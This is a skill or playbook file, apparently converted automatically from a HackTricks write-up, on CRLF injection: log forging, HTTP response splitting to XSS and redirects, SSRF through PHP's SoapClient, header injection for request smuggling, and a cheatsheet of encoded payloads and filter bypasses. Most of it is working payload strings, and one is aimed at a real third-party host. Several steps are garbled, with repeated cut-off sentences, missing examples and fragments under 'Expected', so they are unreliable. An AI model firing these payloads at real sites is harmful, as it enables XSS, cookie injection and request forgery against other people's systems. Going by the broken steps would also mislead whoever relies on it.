---
id: challenge-crlf-0d-0a-injection-795e8b
name: CRLF (%0D%0A) Injection
description: HTTP Response Splitting is a security vulnerability that arises when an attacker exploits the structure of HTTP responses. This structure separates headers from the body using a specific character sequence, Carriage Return (CR) followed by Line Feed (LF), collectively termed as CRLF. If an attacker manages to insert a CRLF sequence into a response header, they can effectively manipulate the subsequent response content. This type of manipulation can lead to severe security issues, notably Cross-site Scripting (XSS).
category: web
triggers: [crlf 0d 0a injection, xss, unknown, crlf, injection]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-2305c05c53cc
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# CRLF (%0D%0A) Injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-2305c05c53cc.json` (`TECH-4BE622C2A9C7866E`)
**Source validation:** `imported`

## When to use

- CRLF (%0D%0A) Injection
- xss
- Unknown

## Steps

### 1. Example: CRLF Injection in a Log File

Example from here Consider a log file in an admin panel that follows the format: IP - Time - Visited Path. A typical entry might look like: An attacker can exploit a CRLF injection to manipulate this log. By injecting CRLF characters into the HTTP request, the attacker can alter the output stream and fabricate log entries. For instance, an injected sequence might transform the log entry into: Here, %0d and %0a represent the URL-encoded forms of CR and LF. Post-attack, the log would misleadingly Documented artifact: {target_ip} - 08:15 - /index.php?page=home

**Expected:** output stream and fabricate log entries.

### 2. Example: CRLF Injection in a Log File (command 2)

Example from here Consider a log file in an admin panel that follows the format: IP - Time - Visited Path. A typical entry might look like: An attacker can exploit a CRLF injection to manipulate this log. By injecting CRLF characters into the HTTP request, the attacker can alter the output stream and fabricate log entries. For instance, an injected sequence might transform the log entry into: Here, %0d and %0a represent the URL-encoded forms of CR and LF. Post-attack, the log would misleadingly

```bash
/index.php?page=home&%0d%0a127.0.0.1 - 08:15 - /index.php?page=home&restrictedaction=edit
```

**Expected:** output stream and fabricate log entries.

### 3. Example: CRLF Injection in a Log File (command 3)

Example from here Consider a log file in an admin panel that follows the format: IP - Time - Visited Path. A typical entry might look like: An attacker can exploit a CRLF injection to manipulate this log. By injecting CRLF characters into the HTTP request, the attacker can alter the output stream and fabricate log entries. For instance, an injected sequence might transform the log entry into: Here, %0d and %0a represent the URL-encoded forms of CR and LF. Post-attack, the log would misleadingly Documented artifact: IP - Time - Visited Path {target_ip} - 08:15 - /index.php?page=home& 127.0.0.1 - 08:15 - /index.php?page=home&restrictedaction=edit

**Expected:** output stream and fabricate log entries.

### 4. An example of HTTP Response Splitting leading to Redirect

From https://medium.com/bugbountywriteup/bugbounty-exploiting-crlf-injection-can-lands-into-a-nice-bounty-159525a9cb62 Browser to: And the server responses with the header: Other example: (from https://www.acunetix.com/websitesecurity/crlf-injection/) Documented artifact: http://www.example.com/somepage.php?page=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E

**Expected:** /%0d%0aLocation:%20http://myweb.com ... Location: http://myweb.com

### 5. In URL Path

You can send the payload inside the URL path to control the response from the server (example from here): Check more examples in: {% embed url="https://github.com/EdOverflow/bugbounty-cheatsheet/blob/master/cheatsheets/crlf.md" %}

**Expected:** http://stagecafrstore.starbucks.com/%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E http://stagecafrstore.starbucks.com/%3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E

### 6. SSRF and HTTP Request Injection via CRLF

CRLF injection can be utilized to craft and inject an entirely new HTTP request. A notable example of this is the vulnerability in PHP's SoapClient class, specifically within the user_agent parameter. By manipulating this parameter, an attacker can insert additional headers and body content, or even inject a new HTTP request entirely. Below is a PHP example demonstrating this exploitation:

```bash
$target = 'http://127.0.0.1:9090/test'; 
$post_string = 'variable=post value';
$crlf = array(
    'POST /proxy HTTP/1.1',
    'Host: local.host.htb',
    'Cookie: PHPSESSID=[PHPSESSID]',
    'Content-Type: application/x-www-form-urlencoded',
    'Content-Length: '.(string)strlen($post_string),
    "\r\n",
    $post_string
);

$client = new SoapClient(null,
    array(
        'uri'=>$target,
        'location'=>$target,
        'user_agent'=>"IGN\r\n\r\n".join("\r\n",$crlf)
    )
);

# Put a netcat listener on port 9090
$client->__soapCall("test", []);
```

### 7. Header Injection to Request Smuggling

For more info about this technique and potential problems check the original source. You can inject essential headers to ensure the back-end keeps the connection open after responding to the initial request: Afterward, a second request can be specified. This scenario typically involves HTTP request smuggling, a technique where extra headers or body elements appended by the server post-injection can lead to various security exploits. Exploitation: 1. Malicious Prefix Injection: This method involv

**Expected:** GET /%20HTTP/1.1%0d%0aHost:%20redacted.net%0d%0aConnection:%20keep-alive%0d%0a%0d%0a HTTP/1.1

### 8. CHEATSHEET

Cheatsheet from here Documented artifact: 1. HTTP Response Splitting • /%0D%0ASet-Cookie:mycookie=myvalue (Check if the response is setting this cookie) 2. CRLF chained with Open Redirect • //www.google.com/%2F%2E%2E%0D%0AHeader-Test:test2 • /www.google.com/%2E%2E%2F%0D%0AHeader-Test:test2 • /google.com/%2F..%0D%0AHeader-Test:test2 • /%0d%0aLocation:%20http://example.com 3. CRLF Injection to XSS • /%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23 • /%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E 4. Filter Bypass • %E5%98%8A = %0A = \u560a • %E5%98%8D = %0D = \u560d • %E5%98%BE = %3E = \u563e (>) • %E5%98%BC = %3C = \u563c (<) • Payload = %E5%98%8A%E5%98%8DSet-Cookie:%20test

## Placeholders to review

`POST`, `PHPSESSID`, `IGN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
